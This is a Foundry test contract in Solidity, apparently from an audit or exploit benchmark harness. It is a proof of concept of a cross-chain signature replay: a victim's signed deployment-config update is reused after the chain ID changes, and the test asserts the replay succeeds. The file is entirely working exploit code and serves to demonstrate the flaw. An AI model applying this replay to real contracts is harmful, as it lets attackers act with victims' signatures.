// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L05_r2 is ExhibitHarness {
    address alice;
    address bob;
    bytes32 xProj;
    bytes32 xReq;
    string constant SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        _setup();
        _firstUpdate();
        _submitProof();
        _replayOnFork();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        xProj = keccak256("crosschain-project");
        vm.prank(alice);
        xReq = blueprint.createAgentWithToken(xProj, "proposal", address(0), SERVER, address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(xProj, xReq);
    }

    function _firstUpdate() private {
        string memory cfg = "config-v1";
        bytes32 digest = blueprint.getRequestDeploymentDigest(xProj, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), xProj, xReq, cfg, sig);
    }

    function _submitProof() private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(xProj, xReq, "proof-v1");
    }

    function _replayOnFork() private {
        string memory cfg = "config-v1";
        bytes32 digest = blueprint.getRequestDeploymentDigest(xProj, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.chainId(block.chainid + 1);

        vm.prank(bob);
        bool ok;
        try blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), xProj, xReq, cfg, sig) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "cross-chain replay failed");
    }
}
